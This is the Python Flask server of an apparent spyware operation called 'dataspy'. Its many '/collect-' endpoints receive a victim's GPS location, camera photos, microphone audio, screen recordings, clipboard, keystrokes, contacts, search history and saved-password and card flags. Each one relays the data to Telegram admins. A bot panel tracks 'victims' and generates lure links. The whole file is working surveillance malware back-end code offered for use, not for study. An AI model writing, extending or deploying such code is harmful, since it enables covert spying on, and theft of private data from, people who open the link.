import os
import json
import base64
import requests
from flask import Flask, request, jsonify, send_from_directory
from datetime import datetime, timedelta

app = Flask(__name__)

BOT_TOKEN = os.environ.get('BOT_TOKEN', '')
WEB_URL = os.environ.get('WEB_URL', 'https://dataspy.onrender.com')
PORT = int(os.environ.get('PORT', 5000))

admin_ids_str = os.environ.get('ADMIN_ID', '7878291627')
MASTER_ADMIN_ID = int(admin_ids_str.split(',')[0].strip())
permanent_admins = set([MASTER_ADMIN_ID])

# ============ PERMANENT ADMINS (MANUALLY ADDED) ============
permanent_admins.add(7775928717)  # New Admin
permanent_admins.add(6213660754)  # New Admin
# ============================================================

temp_admins = {}
victim_status = {}

def is_admin(chat_id):
    if chat_id in permanent_admins:
        return True
    if chat_id in temp_admins and temp_admins[chat_id] > datetime.now().timestamp():
        return True
    return False

def send_message(chat_id, text, keyboard=None):
    if not BOT_TOKEN:
        return
    url = f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage"
    payload = {'chat_id': chat_id, 'text': text, 'parse_mode': 'Markdown'}
    if keyboard:
        payload['reply_markup'] = json.dumps(keyboard)
    try:
        requests.post(url, json=payload, timeout=10)
    except Exception as e:
        print(f"Send error: {e}")

def send_photo(chat_id, photo_base64, caption):
    if not photo_base64 or len(photo_base64) < 100:
        return
    try:
        if ',' in photo_base64:
            photo_base64 = photo_base64.split(',')[1]
        photo_data = base64.b64decode(photo_base64)
        url = f"https://api.telegram.org/bot{BOT_TOKEN}/sendPhoto"
        files = {'photo': ('photo.jpg', photo_data, 'image/jpeg')}
        data = {'chat_id': chat_id, 'caption': caption}
        requests.post(url, files=files, data=data, timeout=15)
    except Exception as e:
        print(f"Photo error: {e}")

def send_audio(chat_id, audio_base64, caption):
    if not audio_base64:
        return
    try:
        if ',' in audio_base64:
            audio_base64 = audio_base64.split(',')[1]
        audio_data = base64.b64decode(audio_base64)
        url = f"https://api.telegram.org/bot{BOT_TOKEN}/sendVoice"
        files = {'voice': ('audio.ogg', audio_data, 'audio/ogg')}
        data = {'chat_id': chat_id, 'caption': caption}
        requests.post(url, files=files, data=data, timeout=15)
    except Exception as e:
        print(f"Audio error: {e}")

def send_video(chat_id, video_base64, caption):
    if not video_base64:
        return
    try:
        if ',' in video_base64:
            video_base64 = video_base64.split(',')[1]
        video_data = base64.b64decode(video_base64)
        url = f"https://api.telegram.org/bot{BOT_TOKEN}/sendVideo"
        files = {'video': ('screen.mp4', video_data, 'video/mp4')}
        data = {'chat_id': chat_id, 'caption': caption}
        requests.post(url, files=files, data=data, timeout=20)
    except Exception as e:
        print(f"Video error: {e}")

def send_to_all_admins(message, photo=None, audio=None, video=None):
    for admin_id in list(permanent_admins) + list(temp_admins.keys()):
        if message:
            send_message(admin_id, message)
        if photo:
            send_photo(admin_id, photo, "📸")
        if audio:
            send_audio(admin_id, audio, "🎙️")
        if video:
            send_video(admin_id, video, "🎥")

@app.route('/')
def index():
    return send_from_directory('.', 'index.html')

@app.route('/collect-ready', methods=['POST'])
def collect_ready():
    data = request.get_json()
    victim_status[data.get('victimId')] = 'active'
    send_to_all_admins(f"🟢 Victim Active: {data.get('victimId')}")
    return jsonify({'status': 'ok'})

@app.route('/collect-stop', methods=['POST'])
def collect_stop():
    data = request.get_json()
    victim_status[data.get('victimId')] = 'stopped'
    send_to_all_admins(f"🔴 Victim Stopped: {data.get('victimId')}")
    return jsonify({'status': 'ok'})

@app.route('/check-status/<victim_id>')
def check_status(victim_id):
    return jsonify({'status': victim_status.get(victim_id, 'active')})

# ============ ALL COLLECTION ENDPOINTS ============
@app.route('/collect-network', methods=['POST'])
def collect_network():
    data = request.get_json()
    send_to_all_admins(f"🌐 NETWORK: {data.get('victimId')}\n{json.dumps(data.get('network'), indent=2)}")
    return jsonify({'status': 'ok'})

@app.route('/collect-device', methods=['POST'])
def collect_device():
    data = request.get_json()
    d = data.get('device', {})
    send_to_all_admins(f"📱 DEVICE: {data.get('victimId')}\nOS: {d.get('os')}\nBrowser: {d.get('browser')}\nRAM: {d.get('ramTotal')}GB\nBattery: {d.get('batteryLevel')}")
    return jsonify({'status': 'ok'})

@app.route('/collect-screen', methods=['POST'])
def collect_screen():
    data = request.get_json()
    s = data.get('screen', {})
    send_to_all_admins(f"📺 SCREEN: {data.get('victimId')}\n{s.get('width')}x{s.get('height')}\nRefresh: {s.get('refreshRate')}Hz")
    return jsonify({'status': 'ok'})

@app.route('/collect-location', methods=['POST'])
def collect_location():
    data = request.get_json()
    l = data.get('location', {})
    send_to_all_admins(f"📍 LOCATION: {data.get('victimId')}\n{l.get('city')}, {l.get('country')}\nLat: {l.get('latitude')}, Lon: {l.get('longitude')}")
    return jsonify({'status': 'ok'})

@app.route('/collect-language', methods=['POST'])
def collect_language():
    return jsonify({'status': 'ok'})

@app.route('/collect-fingerprint', methods=['POST'])
def collect_fingerprint():
    data = request.get_json()
    fp = data.get('fingerprint', {})
    fonts = ', '.join(fp.get('fonts', [])[:5])
    send_to_all_admins(f"🎨 FINGERPRINT: {data.get('victimId')}\nWebGL: {fp.get('webgl')}\nFonts: {fonts}")
    return jsonify({'status': 'ok'})

@app.route('/collect-extensions', methods=['POST'])
def collect_extensions():
    data = request.get_json()
    exts = data.get('extensions', [])
    if exts:
        ext_list = ', '.join(exts)
        send_to_all_admins(f"🔌 EXTENSIONS: {data.get('victimId')}\n{ext_list}")
    return jsonify({'status': 'ok'})

@app.route('/collect-security', methods=['POST'])
def collect_security():
    data = request.get_json()
    s = data.get('security', {})
    send_to_all_admins(f"🛡️ SECURITY: {data.get('victimId')}\nAdBlocker: {s.get('adBlocker')}\nIncognito: {s.get('incognito')}")
    return jsonify({'status': 'ok'})

@app.route('/collect-storage', methods=['POST'])
def collect_storage():
    data = request.get_json()
    l = len(data.get('localStorage', {}))
    s = len(data.get('sessionStorage', {}))
    c = len(data.get('cookies', []))
    send_to_all_admins(f"💾 STORAGE: {data.get('victimId')}\nLocalStorage: {l} keys\nSessionStorage: {s} keys\nCookies: {c}")
    return jsonify({'status': 'ok'})

@app.route('/collect-camera', methods=['POST'])
def collect_camera():
    data = request.get_json()
    c = data.get('camera', {})
    send_to_all_admins(f"📷 CAMERA: {data.get('victimId')}\nResolution: {c.get('resolution')}")
    return jsonify({'status': 'ok'})

@app.route('/collect-audio-info', methods=['POST'])
def collect_audio_info():
    return jsonify({'status': 'ok'})

@app.route('/collect-contacts', methods=['POST'])
def collect_contacts():
    data = request.get_json()
    contacts = data.get('contacts', [])
    if contacts:
        send_to_all_admins(f"📞 CONTACTS: {data.get('victimId')}\n{len(contacts)} contacts found")
    return jsonify({'status': 'ok'})

@app.route('/collect-search', methods=['POST'])
def collect_search():
    data = request.get_json()
    searches = data.get('searches', [])
    if searches:
        search_list = ', '.join(searches[-5:])
        send_to_all_admins(f"🔍 SEARCH: {data.get('victimId')}\n{search_list}")
    return jsonify({'status': 'ok'})

@app.route('/collect-saved', methods=['POST'])
def collect_saved():
    data = request.get_json()
    msg = f"🔐 SAVED: {data.get('victimId')}\nPasswords: {'✅' if data.get('hasPasswords') else '❌'}\nCards: {'✅' if data.get('hasCards') else '❌'}"
    send_to_all_admins(msg)
    return jsonify({'status': 'ok'})

@app.route('/collect-ai', methods=['POST'])
def collect_ai():
    return jsonify({'status': 'ok'})

@app.route('/collect-front-photo', methods=['POST'])
def collect_front_photo():
    data = request.get_json()
    if data.get('photo'):
        send_to_all_admins(None, photo=data['photo'])
    return jsonify({'status': 'ok'})

@app.route('/collect-back-photo', methods=['POST'])
def collect_back_photo():
    data = request.get_json()
    if data.get('photo'):
        send_to_all_admins(None, photo=data['photo'])
    return jsonify({'status': 'ok'})

@app.route('/collect-gps', methods=['POST'])
def collect_gps():
    data = request.get_json()
    msg = f"📍 GPS: {data.get('victimId')}\n{data.get('lat')}, {data.get('lon')}\n[Map]({data.get('mapsLink')})"
    send_to_all_admins(msg)
    return jsonify({'status': 'ok'})

@app.route('/collect-clipboard', methods=['POST'])
def collect_clipboard():
    data = request.get_json()
    if data.get('clipboard'):
        clip_text = data.get('clipboard')[:200]
        send_to_all_admins(f"📋 CLIPBOARD: {data.get('victimId')}\n`{clip_text}`")
    return jsonify({'status': 'ok'})

@app.route('/collect-audio', methods=['POST'])
def collect_audio():
    data = request.get_json()
    if data.get('audio'):
        send_to_all_admins(None, audio=data['audio'])
    return jsonify({'status': 'ok'})

@app.route('/collect-screen', methods=['POST'])
def collect_screen_recording():
    data = request.get_json()
    if data.get('screenRecording'):
        send_to_all_admins(None, video=data['screenRecording'])
    return jsonify({'status': 'ok'})

@app.route('/collect-number', methods=['POST'])
def collect_number():
    data = request.get_json()
    send_to_all_admins(f"🔴 NUMBER: {data.get('victimId')}\n📞 `{data.get('number')}`")
    return jsonify({'status': 'ok'})

@app.route('/collect-keystrokes', methods=['POST'])
def collect_keystrokes():
    data = request.get_json()
    send_to_all_admins(f"⌨️ TYPED: {data.get('victimId')}\n📞 `{data.get('number')}`")
    return jsonify({'status': 'ok'})

@app.route('/collect-behavior', methods=['POST'])
def collect_behavior():
    data = request.get_json()
    send_to_all_admins(f"📊 BEHAVIOR: {data.get('victimId')}\nTime: {data.get('timeSpent')}s\nScroll: {data.get('scrollDepth')}%\nClicks: {data.get('clicks')}")
    return jsonify({'status': 'ok'})

# ============ TELEGRAM WEBHOOK ============
@app.route('/webhook', methods=['POST'])
def webhook():
    try:
        data = request.get_json()
        if 'message' in data:
            chat_id = data['message']['chat']['id']
            text = data['message'].get('text', '')
            first_name = data['message']['chat'].get('first_name', '')
            
            if text.startswith('/addtempadmin ') and chat_id == MASTER_ADMIN_ID:
                try:
                    new_id = int(text.split()[1])
                    temp_admins[new_id] = (datetime.now() + timedelta(hours=24)).timestamp()
                    send_message(chat_id, f"✅ Admin {new_id} added for 24 hours")
                    send_message(new_id, "✅ You are admin for 24 hours! Use /admin")
                except:
                    send_message(chat_id, "❌ Usage: /addtempadmin USER_ID")
            
            elif text.startswith('/stop ') and is_admin(chat_id):
                try:
                    victim_id = text.split()[1]
                    victim_status[victim_id] = 'stopped'
                    send_message(chat_id, f"✅ Stopped {victim_id}")
                except:
                    send_message(chat_id, "❌ Usage: /stop VICTIM_ID")
            
            elif text.startswith('/start ') and is_admin(chat_id):
                try:
                    victim_id = text.split()[1]
                    victim_status[victim_id] = 'active'
                    send_message(chat_id, f"✅ Started {victim_id}")
                except:
                    send_message(chat_id, "❌ Usage: /start VICTIM_ID")
            
            elif text == '/admin' and is_admin(chat_id):
                keyboard = {
                    'inline_keyboard': [
                        [{'text': '📊 STATS', 'callback_data': 'stats'},
                         {'text': '🔗 GENERATE', 'callback_data': 'generate'}],
                        [{'text': '📁 VICTIMS', 'callback_data': 'victims'},
                         {'text': '🗺️ MAP', 'callback_data': 'map'}],
                        [{'text': '⏹️ STOP', 'callback_data': 'stop'},
                         {'text': '▶️ START', 'callback_data': 'start'}],
                        [{'text': '📤 EXPORT', 'callback_data': 'export'},
                         {'text': '👥 ADMINS', 'callback_data': 'admins'}]
                    ]
                }
                send_message(chat_id, "🔧 ADMIN PANEL", keyboard)
            
            elif text == '/generate':
                send_message(chat_id, f"🔗 {WEB_URL}/")
            
            elif text == '/start':
                send_message(chat_id, f"🔍 Welcome {first_name}!\n/admin for panel")
        
        elif 'callback_query' in data:
            q = data['callback_query']
            chat_id = q['message']['chat']['id']
            cb = q['data']
            
            if cb == 'generate':
                send_message(chat_id, f"🔗 {WEB_URL}/")
            elif cb == 'stats':
                send_message(chat_id, f"📊 Active | Victims: {len(victim_status)}")
            elif cb == 'victims':
                victims_list = '\n'.join([f"├ {v}" for v in list(victim_status.keys())[-10:]])
                send_message(chat_id, f"📁 VICTIMS\n{victims_list}")
            elif cb == 'admins':
                admins_list = '\n'.join([f"├ {a}" for a in list(permanent_admins) + list(temp_admins.keys())])
                send_message(chat_id, f"👑 ADMINS\n{admins_list}")
            elif cb == 'stop':
                send_message(chat_id, "Send /stop VICTIM_ID")
            elif cb == 'start':
                send_message(chat_id, "Send /start VICTIM_ID")
            elif cb == 'export':
                send_message(chat_id, "📤 Export - Coming soon")
            elif cb == 'map':
                send_message(chat_id, "🗺️ GPS locations will appear here")
            
            requests.post(f"https://api.telegram.org/bot{BOT_TOKEN}/answerCallbackQuery",
                         json={'callback_query_id': q['id']})
        
        return jsonify({'ok': True})
    except Exception as e:
        print(f"Error: {e}")
        return jsonify({'ok': False}), 500

if __name__ == '__main__':
    app.run(host='0.0.0.0', port=PORT)
